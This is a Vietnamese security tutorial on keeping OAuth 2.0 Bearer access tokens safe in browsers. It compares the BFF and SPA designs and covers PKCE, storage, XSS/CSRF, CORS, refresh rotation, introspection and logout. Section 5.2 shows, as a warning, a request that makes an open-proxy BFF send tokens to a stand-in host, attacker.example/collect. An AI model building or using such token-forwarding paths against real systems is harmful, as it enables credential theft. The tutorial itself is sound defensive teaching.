# Token trong browser: bảo vệ Bearer access token trong OAuth 2.0

**Browser** là môi trường phổ biến để chạy ứng dụng web, nhưng không phải nơi có thể giữ bí mật như một backend được quản trị. Trong OAuth 2.0, khi ứng dụng dùng **Bearer access token** để gọi API, ai nắm được chuỗi token đều có thể thử trình token để sử dụng những quyền được cấp, trừ khi token có ràng buộc người trình bổ sung. Vì thế, việc đưa access token vào JavaScript, bộ nhớ hoặc nơi lưu trữ của trình duyệt cần được xem là một **quyết định kiến trúc bảo mật**, không chỉ là chi tiết lập trình frontend.

Với **opaque access token**, browser không thể suy ra scope, audience, hạn dùng hoặc trạng thái thu hồi từ nội dung chuỗi. **Resource Server (RS)** thường kiểm tra token qua **Token Introspection (RFC 7662)** hoặc nguồn trạng thái có thẩm quyền. Nhưng **opaque không đồng nghĩa chống bị đánh cắp**: nếu token Bearer bị lộ qua XSS, browser extension, URL hoặc log, nó vẫn có thể được trình lại cho đến khi hết hạn, bị thu hồi hoặc bị cơ chế sender constraint chặn.

Bài học **“Token trong browser”** thuộc chương **Bearer token** tập trung vào hai cách thiết kế chính: **Backend for Frontend (BFF)** giữ token ở server và browser chỉ có session cookie, hoặc **Single-Page Application (SPA)** trực tiếp sở hữu access token. Nội dung đi từ Authorization Code + PKCE, lưu trữ token, XSS/CSRF, CORS, refresh token rotation đến introspection, audience/scope, caching, logout và khả năng chịu lỗi.

> **Nguyên tắc thiết kế:** Nếu browser không cần đọc OAuth access token, **đừng đưa token vào JavaScript**. BFF có thể giảm đáng kể bề mặt lộ token; tuy nhiên cả BFF lẫn SPA đều phải thực thi các kiểm soát bảo mật còn lại.

## 1. Bearer token và opaque token là hai khái niệm khác nhau

**Bearer** mô tả **cách sử dụng token**: bên giữ token trình token tới RS, thường qua `Authorization: Bearer ...` theo RFC 6750.

**Opaque** mô tả **cách RS nhìn nhận nội dung token**: RS không được dựa vào cấu trúc chuỗi token để suy diễn claims và quyền. Nó có thể là một giá trị tham chiếu được AS sinh ngẫu nhiên.

Ví dụ request:

```http
GET /v1/orders/ord-123 HTTP/1.1
Host: api.orders.example
Authorization: Bearer opq_Z8x7kR...opaque-value...
```

Cần hiểu bốn sự thật:

1. Opaque access token **có thể là Bearer token**; JWT access token cũng có thể là Bearer.
2. **Bearer token cần được bảo vệ như một credential**. Không gửi qua URL, log, analytics hoặc debug console.
3. Một token có `active: true` không tự động có quyền tại API hiện tại. RS phải kiểm tra **audience, scope và quyền tài nguyên**.
4. Token dùng trong browser có threat model khác token chỉ xuất hiện trong backend; khả năng chạy script không đáng tin là yếu tố quyết định.

### 1.1. Những vai trò liên quan

| Thành phần | Trách nhiệm | Dữ liệu nhạy cảm |
| --- | --- | --- |
| **Browser / SPA** | Giao diện và request thay mặt người dùng | Access token nếu SPA trực tiếp cầm token; session cookie nếu có BFF |
| **Authorization Server (AS)** | Đăng nhập khi cần, đánh giá grant, cấp token, thu hồi | Client credentials, grant, access/refresh token state |
| **BFF** | Xử lý OAuth, session, gọi API thay browser | Access/refresh token, server-side session store |
| **Resource Server (RS)** | Xác minh token và phân quyền API | Token hoặc metadata khi xử lý request |
| **Introspection endpoint** | Cung cấp trạng thái và metadata token cho caller được phép | `active`, `aud`, `scope`, `sub`, `exp` |
| **API gateway** | Kiểm tra route, xác thực hoặc truyền identity đã xác minh | Ngữ cảnh danh tính và Bearer token nếu được chuyển tiếp |

## 2. Hai kiến trúc chủ đạo cho web application

### 2.1. Backend for Frontend — OAuth token ở server

```mermaid
flowchart LR
    B["Browser<br/>session cookie"] -->|"HTTPS"| F["BFF"]
    F -->|"OAuth request"| AS["Authorization Server"]
    AS -->|"opaque token"| F
    F -->|"Bearer access token"| RS["Orders API"]
    RS -.->|"introspection"| AS
```

Browser giữ một **session identifier** trong cookie bảo vệ, còn BFF lưu OAuth access token và refresh token (nếu có) ở server. Browser gọi các endpoint BFF; BFF kiểm tra session, áp dụng policy rồi gọi RS bằng token phù hợp.

**Ưu điểm:** JavaScript không có quyền truy cập trực tiếp chuỗi OAuth token, BFF có thể dùng confidential client authentication, refresh token được quản lý phía server, route được allowlist và audit tập trung.

**Giới hạn:** BFF cần vận hành session/token store, scale, session expiry, CSRF protection và chống open proxy. XSS vẫn có thể **gửi request bằng session đang đăng nhập**, dù khó trích xuất OAuth token từ JavaScript.

### 2.2. SPA trực tiếp sở hữu access token

```mermaid
flowchart LR
    B["Browser SPA<br/>JS có access token"] -->|"Authorization Code + PKCE"| AS["Authorization Server"]
    AS -->|"opaque token"| B
    B -->|"Authorization: Bearer"| RS["Orders API"]
    RS -.->|"introspection"| AS
```

SPA là **public client**: mã nguồn JavaScript được phân phối tới browser, vì vậy không thể giữ `client_secret` bí mật như backend. SPA dùng **Authorization Code + PKCE** để nhận token rồi gắn vào header Authorization khi gọi API trực tiếp.

**Ưu điểm:** không cần proxy toàn bộ request qua BFF; frontend có thể gọi nhiều API độc lập.

**Đánh đổi:** JavaScript có thể đọc access token; script XSS, thư viện bị xâm nhập hoặc extension độc hại có thể **lấy token hoặc gọi API ngay trong origin**. Việc đổi từ localStorage sang memory chỉ giảm một số nguy cơ lưu trữ, không loại bỏ khả năng mã đang chạy lạm dụng token.

### 2.3. Token-mediating backend không hoàn toàn giống BFF

Có mô hình backend thực hiện OAuth code exchange và refresh token, nhưng **gửi access token tới JavaScript** để SPA gọi API. Mô hình này giảm số loại credential browser giữ, nhưng **access token vẫn có thể bị XSS đánh cắp**. Nó không có cùng ranh giới giữ token như BFF đầy đủ.

| Tiêu chí | BFF đầy đủ | SPA trực tiếp | Backend trung gian trả access token |
| --- | --- | --- | --- |
| JS đọc được OAuth access token? | **Không** nếu thiết kế đúng | **Có** | **Có** |
| Refresh token ở JS? | Không | Có thể nếu AS cấp | Có thể tránh được |
| Cookie session | Thường có | Không bắt buộc | Thường có |
| XSS trích xuất access token | Khó hơn đáng kể | Có thể | Có thể |
| XSS gọi API thay người dùng | Vẫn có nguy cơ | Có nguy cơ | Có nguy cơ |
| CSRF với cookie | Cần phòng vệ | Phụ thuộc cơ chế auth | Cần phòng vệ |
| Độ phức tạp server | Cao hơn | Thấp hơn | Trung gian |

**Lựa chọn thực tế:** khi ứng dụng xử lý dữ liệu nhạy cảm và có backend đáng tin, ưu tiên đánh giá BFF; chỉ chọn browser trực tiếp giữ token khi lợi ích kiến trúc được cân nhắc với rủi ro.

## 3. Authorization Code + PKCE cho browser

**RFC 7636 (PKCE)** bảo vệ authorization code exchange, nhất là với public clients. Ứng dụng mới nên dùng **Authorization Code + PKCE (S256)** thay vì implicit grant đưa access token trực tiếp về browser qua fragment.

Các giá trị quan trọng:

- `code_verifier`: chuỗi ngẫu nhiên có entropy đủ mạnh được client sinh cho giao dịch.
- `code_challenge`: giá trị dẫn xuất từ verifier, thường qua `S256`.
- `state`: ràng buộc authorization response với giao dịch đã bắt đầu, phòng response injection/login CSRF.
- `redirect_uri`: callback được đăng ký và xác minh chính xác.
- `scope`: quyền được yêu cầu, ví dụ `orders.read`.
- `resource`: chỉ định API đích theo **RFC 8707**, nếu AS hỗ trợ.
- **Issuer/authorization server context**: phải được kiểm tra để tránh nhầm lẫn giữa các AS khi client tích hợp nhiều nhà cung cấp.

### 3.1. Luồng SPA

```mermaid
sequenceDiagram
    autonumber
    participant B as Browser SPA
    participant AS as Authorization Server
    participant RS as Orders API
    B->>B: Tạo state, code_verifier và S256 challenge
    B->>AS: /authorize + client_id, scope, resource, state, challenge
    AS->>AS: Xác thực, xét grant và policy
    AS-->>B: Redirect callback với code + state
    B->>B: Kiểm tra state, issuer và transaction
    B->>AS: POST /token + code_verifier
    AS-->>B: Opaque access token + expires_in
    B->>RS: Authorization: Bearer opaque-token
    RS->>AS: Introspection qua caller đã xác thực
    AS-->>RS: active, aud, scope, exp...
    RS-->>B: Dữ liệu được phép hoặc lỗi
```

Authorization request minh họa (placeholder không phải giá trị thật):

```http
GET /authorize?response_type=code&client_id=sales-spa&redirect_uri=https%3A%2F%2Fapp.example%2Fcallback&scope=orders.read&resource=https%3A%2F%2Fapi.orders.example&state=RANDOM_STATE&code_challenge=PKCE_CHALLENGE&code_challenge_method=S256 HTTP/1.1
Host: auth.example
```

Token request:

```http
POST /token HTTP/1.1
Host: auth.example
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=AUTHORIZATION_CODE&redirect_uri=https%3A%2F%2Fapp.example%2Fcallback&client_id=sales-spa&code_verifier=ORIGINAL_VERIFIER
```

Trong thực tế phải sinh và kiểm tra `state`, verifier, issuer, redirect đúng giao dịch. **Không nhúng `client_secret` vào JavaScript** để cố biến SPA thành confidential client.

### 3.2. PKCE không ngăn XSS dùng access token

PKCE chống việc authorization code bị đổi bởi bên không sở hữu verifier, nhưng **không ngăn script độc hại trong origin đọc token đã phát hành** hoặc gọi API bằng cookie/session. OAuth flow đúng là điều kiện cần, không phải giải pháp đầy đủ cho browser security.

## 4. Nơi lưu token và mức độ rủi ro

| Nơi lưu | Thuận lợi | Hạn chế bảo mật |
| --- | --- | --- |
| **Memory của JavaScript** | Không lưu bền qua reload; tránh token nằm trong persistent storage | XSS đang chạy vẫn có thể đọc token hoặc gọi API |
| **`sessionStorage`** | Giữ trạng thái trong tab và qua reload nhất định | JavaScript cùng origin truy cập; không chống XSS |
| **`localStorage`** | Dễ dùng, tồn tại qua phiên/reload | Script cùng origin có thể đọc; tồn tại lâu làm tăng hậu quả rò rỉ |
| **IndexedDB** | Lưu trữ linh hoạt | Script cùng origin truy cập; không phải secret vault |
| **Cookie không HttpOnly** | Tự gửi theo cookie policy | JS đọc được, vẫn có rủi ro CSRF |
| **HttpOnly cookie** | JS thông thường không đọc giá trị | Browser vẫn tự gửi; cần CSRF/session controls |
| **BFF server token store + HttpOnly session cookie** | OAuth token không hiện diện trong JavaScript | Cần bảo vệ token store và session ở backend |

**Memory thường là lựa chọn ít lưu dấu hơn nếu SPA bắt buộc trực tiếp cầm token**, nhưng không phải cơ chế chống XSS hoàn chỉnh. Một token có `expires_in` ngắn và memory-only có thể giảm cửa sổ rủi ro, song script XSS có thể chạy đúng lúc token đang hợp lệ.

### 4.1. Không dùng token trong URL hoặc log

Tránh:

```text
https://api.orders.example/orders?access_token=opq_SECRET
https://app.example/callback?access_token=opq_SECRET
```

URL có thể xuất hiện trong history, reverse-proxy logs, referrer tùy ngữ cảnh, bookmark, monitoring và screenshot. **Ưu tiên Authorization header qua HTTPS**, tránh ghi credential thô vào console hoặc exception/tracing.

### 4.2. Chú ý browser extension và third-party script

Ngay cả khi ứng dụng không có DOM XSS do dữ liệu đầu vào, dependency bị chèn script hoặc browser extension có quyền lớn vẫn có thể tương tác với môi trường web. Cần giới hạn script bên thứ ba, đánh giá dependency, cấu hình CSP và không chia sẻ token cho SDK analytics không cần nó.

## 5. Session cookie an toàn khi triển khai BFF

BFF nên gửi browser một **session ID khó đoán**, không phải OAuth access token hoặc refresh token thô.

Ví dụ:

```http
HTTP/1.1 200 OK
Set-Cookie: __Host-session=RANDOM_SESSION_ID; Path=/; Secure; HttpOnly; SameSite=Lax
Cache-Control: no-store
```

Các thuộc tính:

- **`Secure`** giới hạn gửi cookie trên kết nối bảo mật theo quy tắc browser.
- **`HttpOnly`** ngăn JavaScript thông thường đọc giá trị cookie bằng `document.cookie`.
- **`SameSite=Lax`** giảm một số nguy cơ cross-site request. Tùy luồng có thể cần `Strict` hoặc `None; Secure`, nhưng phải xét login callback và third-party cookie restrictions.
- Tiền tố **`__Host-`** yêu cầu `Secure`, `Path=/` và **không có `Domain`** trên browser có hỗ trợ, giảm nguy cơ cookie injection từ subdomain.
- Giá trị phiên nên đủ ngẫu nhiên, không chứa thông tin quyền/user ở dạng dễ đoán.

Session ở BFF có thể ánh xạ:

```text
session_id (browser cookie)
    -> server-side session / principal
    -> token store:
       access token (Orders audience, orders.read)
       refresh token (nếu được cấp)
       expiry, grant metadata
```

Bảo vệ server-side store bằng ACL, encryption phù hợp, phân tách môi trường và audit. **HttpOnly không khiến session không thể bị lạm dụng**: XSS vẫn có thể gọi BFF API bằng cookie hiện tại.

### 5.1. Cần phân biệt session với token

- **BFF session TTL**: thời gian browser được tiếp tục sử dụng session ở BFF.
- **Access token TTL**: thời gian token có thể được RS chấp nhận theo AS/policy.
- **Refresh token TTL**: thời gian client/BFF còn có thể xin token mới.
- **Introspection cache TTL**: thời gian RS dùng lại trạng thái token đã kiểm tra.

Session còn hạn **không chứng minh access token còn active**. Một access token bị thu hồi không nhất thiết tự xóa session BFF nếu ứng dụng không xử lý trạng thái liên quan.

### 5.2. BFF không được trở thành open proxy

Thiết kế nguy hiểm:

```text
POST /bff/proxy
{"url":"https://attacker.example/collect","headers":{...}}
```

Nếu BFF tự thêm Bearer token rồi gọi **URL do browser chỉ định tùy ý**, token có thể bị gửi tới host không tin cậy và tạo nguy cơ SSRF.

Biện pháp:

1. Chỉ cho phép **backend destinations và route đã đăng ký**.
2. BFF chọn token phù hợp **audience** từ cấu hình, không theo header `X-Audience` do client tự khai.
3. Không forward bừa bãi `Authorization`, `Cookie` hoặc header danh tính từ browser.
4. Chặn redirect hoặc xử lý redirect theo policy để tránh gửi credential sang đích khác.
5. Backend vẫn phải kiểm tra quyền trên resource; BFF không tự biến scope thành quyền đọc mọi dữ liệu.

## 6. SPA gọi API bằng Bearer header

Nếu SPA phải trực tiếp dùng token, một mô hình memory-only có thể như sau:

```typescript
type AccessToken = string;
let accessToken: AccessToken | null = null;

function updateToken(token: AccessToken | null) {
  accessToken = token;
}

async function getOrder(orderId: string): Promise<unknown> {
  const token = accessToken;
  if (!token) throw new Error("Chưa có access token");

  const url = "https://api.orders.example/v1/orders/" +
    encodeURIComponent(orderId);
  const response = await fetch(url, {
    method: "GET",
    headers: { Authorization: "Bearer " + token },
    credentials: "omit",
  });

  if (response.status === 401) {
    throw new Error("Token không được chấp nhận");
  }
  if (response.status === 403) {
    throw new Error("Không đủ quyền");
  }
  if (!response.ok) throw new Error("API không khả dụng hoặc request lỗi");
  return response.json();
}
```

Đây là ví dụ **đường truyền token**, chưa phải toàn bộ OAuth client. Production cần triển khai đăng nhập, refresh/session, error handling và chống XSS bằng thư viện uy tín. Không đưa token vào thông báo lỗi hoặc logging.

`credentials: "omit"` chỉ điều khiển chế độ gửi credential/cookie mặc định của `fetch`; header `Authorization` do code tự thêm vẫn được gửi nếu request hợp lệ. CORS vẫn phải được cấu hình để browser thực hiện cross-origin call.

### 6.1. CORS không phải authorization

**CORS** quyết định origin web nào được browser phép gửi/đọc cross-origin response theo chính sách trình duyệt. **CORS không thay thế việc RS xác minh token**. Server-side clients và công cụ HTTP không bị hạn chế bởi cơ chế CORS của browser theo cách tương tự.

Ví dụ một response preflight được cấu hình cho SPA:

```http
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://app.example
Access-Control-Allow-Methods: GET, POST
Access-Control-Allow-Headers: Authorization, Content-Type
Vary: Origin
```

Các giá trị phải theo **allowlist origin/method/header thực sự**. Không dùng wildcard hoặc phản chiếu mọi origin không tin cậy để “sửa lỗi CORS”; đặc biệt cẩn thận với credentialed requests. Dù CORS cho phép `app.example`, token dành cho Billing API vẫn **không hợp lệ tại Orders API**.

### 6.2. Không ép token vào query để tránh preflight

Việc chuyển access token sang `?access_token=...` chỉ vì muốn bỏ Authorization header làm tăng nguy cơ rò rỉ credential và không giải quyết được chính sách bảo mật. Đừng hạ mức bảo vệ để né CORS.

## 7. XSS: khác biệt giữa “đọc token” và “dùng phiên”

**Cross-Site Scripting (XSS)** cho phép script không đáng tin chạy dưới origin ứng dụng.

Khi access token nằm trong JavaScript, script độc hại có thể:

- Đọc token từ storage, memory, biến toàn cục hoặc interceptor khi có khả năng tiếp cận.
- Gửi token đến máy chủ của attacker.
- Dùng token để gọi API trong hoặc ngoài browser (trong giới hạn token).
- Chờ lần refresh tiếp theo để lấy token mới.

Khi token ở BFF và browser chỉ có HttpOnly session cookie, script thường không thể **đọc trực tiếp OAuth token**, nhưng vẫn có thể:

- Gọi endpoint BFF khi user đang đăng nhập.
- Đọc dữ liệu trả về cho user nếu same-origin policy cho phép.
- Thực hiện thao tác trong phạm vi session nếu thiếu kiểm soát intent/quyền.

Do đó, **BFF giảm nguy cơ token exfiltration, không loại bỏ XSS session abuse**.

### 7.1. Kiểm soát XSS quan trọng

- Render dữ liệu không tin cậy qua cơ chế escaping mặc định của framework.
- Tránh `innerHTML` với dữ liệu chưa sanitize và các DOM sinks nguy hiểm.
- Dùng **Content Security Policy (CSP)** chặt, nonce/hash và allowlist phù hợp.
- Cân nhắc **Trusted Types** cho ứng dụng hỗ trợ để giảm DOM-based XSS.
- Giảm số lượng script bên thứ ba và rà soát supply chain/dependencies.
- Áp **Subresource Integrity** cho tài nguyên tĩnh phù hợp.
- Không đưa token vào DOM attribute, URL, page source hoặc `window` global.
- Thực hiện security testing, fuzzing/sanitization tests với dữ liệu người dùng và API content.

**CSP hoặc memory-only không phải bằng chứng tuyệt đối rằng token không thể bị đánh cắp**.

## 8. CSRF và cơ chế gửi cookie tự động

**Cross-Site Request Forgery (CSRF)** là việc website khác cố khiến browser gửi request được xác thực mà người dùng không chủ định.

### 8.1. SPA dùng Authorization header

Một trang khác thông thường **không biết Bearer token của SPA** để tự điền header Authorization. Vì vậy, request chỉ xác thực bằng header được JavaScript ứng dụng gắn và không dựa vào cookie thường có bề mặt **CSRF truyền thống** khác với cookie-based session.

Tuy nhiên, điều đó không chống được XSS, token theft hay lỗi CORS.

### 8.2. BFF dùng session cookie

Cookie có thể tự đi theo browser policy. Với request thay đổi trạng thái, BFF cần một hoặc nhiều biện pháp:

1. **CSRF token** ràng buộc session, synchronizer-token hoặc double-submit đúng thiết kế.
2. Kiểm tra **Origin/Referer** theo chính sách, đặc biệt với các method thay đổi trạng thái.
3. Dùng `SameSite` phù hợp, nhưng không coi nó thay thế hoàn toàn CSRF defense.
4. Không dùng GET để thay đổi dữ liệu nghiệp vụ.
5. Với tác vụ nhạy cảm, cân nhắc re-authentication/step-up hoặc xác nhận intent.
6. Không xem CORS là bộ lọc ngăn mọi cross-origin request gây side effect.

### 8.3. Login CSRF trên OAuth callback

OAuth redirect cũng cần được bảo vệ. Client phải ràng buộc **`state`** với giao dịch đã bắt đầu, kiểm tra callback và issuer/AS context, tránh cho attacker gắn authorization response vào phiên sai. PKCE bảo vệ code exchange nhưng **không tự thay thế toàn bộ transaction/CSRF defenses**.

## 9. Refresh token trong browser và rotation

Access token có thời hạn ngắn cần cách lấy token mới. BFF có thể giữ refresh token ở server; SPA có thể nhận refresh token **nếu AS cho phép và chính sách bảo mật đáp ứng yêu cầu cho public client**.

Refresh token đặc biệt nhạy cảm vì có thể tạo access token mới. Không tự đưa nó vào `localStorage` để tiện cho reload.

### 9.1. Replay protection của refresh token

Theo **RFC 9700 — OAuth 2.0 Security Best Current Practice**, refresh token được cấp cho public client phải có biện pháp phát hiện/chống replay phù hợp, chẳng hạn **sender-constrained refresh token** hoặc **refresh token rotation**.

Ví dụ rotation:

```text
AS cấp RT1
  -> Client sử dụng RT1 thành công
  -> AS vô hiệu hóa RT1, phát RT2
  -> Nếu RT1 bị trình lại: AS phát hiện reuse theo chính sách
```

Nếu attacker giữ RT1 và tiếp tục dùng sau khi client đã có RT2, AS có thể xử lý token family/grant theo cơ chế của hệ thống. **Đổi chuỗi trong SPA không phải rotation hoàn chỉnh** nếu AS không quản lý trạng thái và phát hiện reuse.

### 9.2. Concurrency giữa nhiều tab

```text
Tab A: gửi RT1 -> thành công, nhận RT2
Tab B: gửi RT1 -> có thể bị coi là reuse
```

Client cần điều phối refresh concurrency giữa các tab/request, tránh hai luồng cùng dùng một refresh token cũ. Hành vi grace/reuse cụ thể phụ thuộc AS; không retry vô hạn RT cũ khi gặp lỗi.

### 9.3. Những điều phải giữ khi refresh

- Không mở rộng scope/audience ngoài grant và chính sách AS.
- Tôn trọng lifetime và inactivity timeout của refresh token.
- Khi logout hoặc phát hiện compromise, thực hiện revocation theo khả năng AS.
- Không log raw refresh token; nếu dùng BFF, lưu trong kho server được bảo vệ.
- Phân biệt token invalid do refresh reuse với lỗi AS timeout.
- Xác định hành vi khi browser reload, mở nhiều tab và mất mạng giữa refresh.

## 10. Introspection của opaque token tại Resource Server

Browser/BFF gửi opaque Bearer token tới RS:

```http
GET /v1/orders/ord-123 HTTP/1.1
Host: api.orders.example
Authorization: Bearer opq_example_access_token
```

RS sử dụng endpoint introspection tin cậy:

```http
POST /oauth2/introspect HTTP/1.1
Host: auth.example
Authorization: Basic <resource-server-credentials>
Content-Type: application/x-www-form-urlencoded

token=opq_example_access_token&token_type_hint=access_token
```

Phản hồi ví dụ:

```json
{
  "active": true,
  "token_type": "Bearer",
  "client_id": "sales-dashboard",
  "sub": "user-42",
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "exp": 1893456000
}
```

Theo **RFC 7662**, `active` là thuộc tính bắt buộc của introspection response thành công. Những trường khác là metadata tùy chọn theo chuẩn, nhưng có thể là điều kiện bắt buộc trong hợp đồng AS–RS để bảo vệ API.

Resource Server phải:

1. Xác minh nguồn response từ AS đáng tin, TLS/caller authentication và schema hợp lệ.
2. Yêu cầu `active` là **JSON boolean `true`**.
3. Kiểm tra audience của token **đúng Orders API**, không chỉ cùng issuer.
4. Kiểm tra chính xác scope `orders.read`, không so substring.
5. Kiểm tra hạn token, sender constraint và những trường bắt buộc khác.
6. Đánh giá chủ thể/tenant/owner/ACL đối với **đơn hàng cụ thể**.
7. Không cấp quyền nếu bất kỳ điều kiện bắt buộc nào thiếu.

**Opaque không có nghĩa browser/SPA không thể biết token còn hạn từ token response**: client có thể sử dụng `expires_in` để biết thời gian nên refresh. Nhưng **quyết định tiếp nhận request thuộc RS**, dựa trên trạng thái và chính sách của AS và dữ liệu API.

### 10.1. Audience khác với CORS origin

CORS của Orders API có thể cho phép browser origin `https://app.example`, nhưng một token có `aud=https://api.billing.example` vẫn **không được dùng tại Orders API**. Audience xác định Resource Server đích; origin chỉ là ngữ cảnh thực thi request của browser.

### 10.2. Token có scope chưa đủ để đọc mọi bản ghi

`orders.read` chỉ là quyền yêu cầu thao tác đọc theo hợp đồng. Nó **không tự cho phép** đọc đơn của user khác, tenant khác hoặc dữ liệu nhạy cảm ngoài quyền. Resource Server vẫn cần **object-level authorization** để tránh BOLA/IDOR.

### 10.3. AS không khả dụng phải fail closed

Nếu introspection timeout, HTTP 5xx hoặc credential của RS bị từ chối, đó là sự cố xác minh chứ **không mặc nhiên chứng minh token inactive**. Nếu RS không có cache còn hạn được policy chấp thuận, phải **không cấp quyền**. Có thể trả `503 Service Unavailable`, không bỏ bước kiểm tra để phục vụ request.

## 11. Logout, hết hạn và thu hồi

Có nhiều khái niệm vòng đời khác nhau:

| Vòng đời | Ai quản lý | Điều cần nhớ |
| --- | --- | --- |
| Access token expiry | AS/RS | Token có thể hết hạn trong khi browser session còn |
| Refresh token expiry/rotation | AS/client | Refresh token có thể bị thu hồi độc lập |
| BFF session expiry/logout | BFF | Session kết thúc không tự chứng minh mọi token đã revoked |
| Introspection cache TTL | RS/gateway | Cache active có thể trễ trạng thái thu hồi |
| Object permission change | RS/policy store | Token active nhưng quyền bản ghi đã thay đổi |

### 11.1. Xóa token khỏi browser chưa đủ

Khi SPA xóa token trong memory/localStorage, token đã bị trích xuất trước đó vẫn có thể được sử dụng tới khi AS/RS từ chối. Nếu yêu cầu, phải gọi **Token Revocation (RFC 7009)** theo cơ chế AS hỗ trợ và xử lý refresh token/grant phù hợp.

Với BFF, logout nên:

1. Vô hiệu hóa session ID trong server store.
2. Gửi cookie hết hạn để browser xóa session cookie, đúng Path/Domain.
3. Thu hồi access/refresh token khi AS và policy yêu cầu.
4. Ngừng dùng token/session đó ở mọi backend instance.
5. Xem xét introspection cache và mục tiêu **revoke → RS deny**.

### 11.2. Cache có thể trì hoãn việc thu hồi

| Thời điểm | Sự kiện | Hành vi có thể |
| --- | --- | --- |
| 10:00:00 | RS introspect, `active: true`, cache 30 giây | Token được chấp nhận sau các kiểm tra khác |
| 10:00:01 | AS thu hồi token | AS chuyển token inactive |
| 10:00:15 | Token cũ được trình lại | RS có thể vẫn dùng cache active |
| 10:00:30 | Cache hết hạn, introspect lại | RS nhận inactive và từ chối |

Nếu mục tiêu chặn token bị thu hồi trong **5 giây**, TTL 30 giây mà không có invalidation không đủ.

Khi response có `exp` (Unix seconds):

```text
remaining = max(0, exp - now - clockSkewMargin)
ttl = min(configuredMaxPositiveTtl, remaining)
```

Không cache kết quả active vượt `exp`; nếu không có `exp` phải có TTL hữu hạn theo hợp đồng hoặc không cache ở API nhạy cảm. Đặt cache key/context phù hợp với issuer, caller/audience và không ghi raw token vào key/log.

## 12. DPoP và sender-constrained token trong browser

**DPoP (RFC 9449)** là cơ chế tạo proof ký trên từng request, giúp ràng buộc token với khóa của client. Điều này có thể giảm khả năng replay **chỉ bằng chuỗi token bị lấy cắp** ở ngoài browser.

Tuy nhiên:

- XSS trong origin có thể còn **sử dụng khóa/proof trong runtime** để gọi API.
- Non-extractable Web Crypto key có thể giảm việc xuất private key nhưng **không ngăn mọi hành vi lạm dụng key bởi script cùng origin**.
- AS và RS phải kiểm tra proof, method/URL, thời gian, nonce/replay defense khi phù hợp và binding token-key.
- **mTLS** có thể dùng trong một số môi trường, nhưng không phải cơ chế thông thường để SPA JavaScript trực tiếp quản lý chứng chỉ/private key.
- Không biến token sender-constrained thành Bearer không ràng buộc khi proxy để “đơn giản hóa” đường gọi.

**Sender constraint là lớp phòng thủ bổ sung, không thay thế chống XSS, giới hạn scope/audience hoặc object authorization.**

## 13. Phản hồi lỗi HTTP và hành vi client

| Tình huống | Mã phản hồi thường phù hợp | Client/BFF nên làm gì? |
| --- | --- | --- |
| Không có token trên route bảo vệ | `401 Unauthorized`, Bearer challenge | Bắt đầu lại auth/session flow phù hợp |
| Token hết hạn/thu hồi/inactive | `401`, có thể `invalid_token` | Thử refresh có giới hạn nếu được phép, hoặc yêu cầu login |
| Token đúng trạng thái nhưng sai audience | `401` theo policy | Không retry cùng token ở API sai |
| Token đủ audience nhưng thiếu scope | `403 Forbidden`, có thể `insufficient_scope` | Không refresh vô hạn; xử lý thiếu quyền |
| Có scope nhưng thiếu quyền bản ghi | `403` hoặc `404` theo policy | Không tiết lộ chi tiết tài nguyên |
| AS introspection lỗi và không có cache hợp lệ | `503 Service Unavailable` khi phù hợp | Không ép user logout như khi token invalid; retry có giới hạn |
| CSRF check thất bại tại BFF | Thường `403` | Không bỏ qua bước kiểm tra |
| BFF session đã vô hiệu hóa | `401` | Xóa state UI, thực hiện auth flow lại |

Ví dụ:

```http
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer realm="orders-api", error="invalid_token"
Cache-Control: no-store
```

Hoặc:

```http
HTTP/1.1 403 Forbidden
WWW-Authenticate: Bearer realm="orders-api", error="insufficient_scope", scope="orders.read"
Cache-Control: no-store
```

Không log full Authorization header, refresh token, session cookie hay response introspection nhạy cảm. Tránh vòng lặp **401 → refresh → 401 → refresh** khi refresh/grant đã không còn hợp lệ.

## 14. Ví dụ tổng hợp: dashboard dùng BFF

```mermaid
sequenceDiagram
    autonumber
    participant B as Browser
    participant F as BFF
    participant AS as Authorization Server
    participant RS as Orders API
    B->>F: GET /login
    F->>F: Tạo state, code_verifier và login transaction
    F-->>B: Redirect tới AS
    B->>AS: /authorize
    AS-->>B: Redirect /oauth/callback với code + state
    B->>F: GET /oauth/callback?code=...&state=...
    F->>F: Kiểm tra state và transaction
    F->>AS: Đổi code + code_verifier, client authentication
    AS-->>F: Opaque access token (+ refresh nếu cấp)
    F->>F: Lưu token phía server, tạo session ID
    F-->>B: Set-Cookie: __Host-session=...; HttpOnly; Secure
    B->>F: GET /app/orders/123 + session cookie
    F->>F: Kiểm tra session/route policy
    F->>RS: GET /orders/123 + Bearer access token
    RS->>AS: Introspect token
    AS-->>RS: active, aud, scope...
    RS->>RS: Kiểm tra quyền đơn hàng
    RS-->>F: Dữ liệu được phép
    F-->>B: JSON đã giới hạn trường dữ liệu
```

Pseudocode BFF endpoint:

```text
function handleReadOrder(request):
    session = sessionStore.findActiveByProtectedCookie(request)
    if session missing:
        return 401

    orderId = validateId(request.path.orderId)
    if orderId invalid:
        return 400

    token = serverTokenManager.getUsableAccessToken(
        session,
        audience = "https://api.orders.example",
        scope = "orders.read"
    )
    if token cannot be obtained safely:
        return denyOrDependencyError()

    upstream = secureGetFromAllowlistedOrdersApi(
        path = "/orders/" + encodePathSegment(orderId),
        bearer = token
    )

    return responseWithOnlyAuthorizedFields(upstream)
```

Đoạn code mang tính thiết kế; trong production cần các biện pháp chống CSRF cho thao tác thay đổi trạng thái, refresh concurrency, timeout, xử lý redirect, token storage và error mapping. Không cho frontend tùy ý chỉ định `url` đích hoặc token để BFF trở thành công cụ chuyển credential sang host khác.

## 15. Những lỗi phổ biến khi đặt token trong browser

### Lỗi 1 — Coi opaque token là không thể bị lấy cắp

Opaque chỉ thay đổi cách diễn giải nội dung token; chuỗi Bearer vẫn là credential. XSS hoặc log leak có thể làm lộ nó.

### Lỗi 2 — Đưa client secret vào SPA bundle

Secret nằm trong mã phân phối công khai không thể được bảo vệ như confidential client credential. Dùng PKCE và public-client registration đúng cách.

### Lỗi 3 — Lưu token lâu dài trong localStorage mà không đánh giá XSS

LocalStorage dễ dùng nhưng JS cùng origin có quyền đọc. Ưu tiên BFF nếu có thể, hoặc cân nhắc memory-only với hạn token ngắn khi phải dùng SPA trực tiếp.

### Lỗi 4 — Nhầm HttpOnly với chống mọi XSS

HttpOnly giảm khả năng đọc cookie, nhưng XSS vẫn có thể dùng browser session để gửi request. Cần CSP, sanitization, policy và kiểm thử.

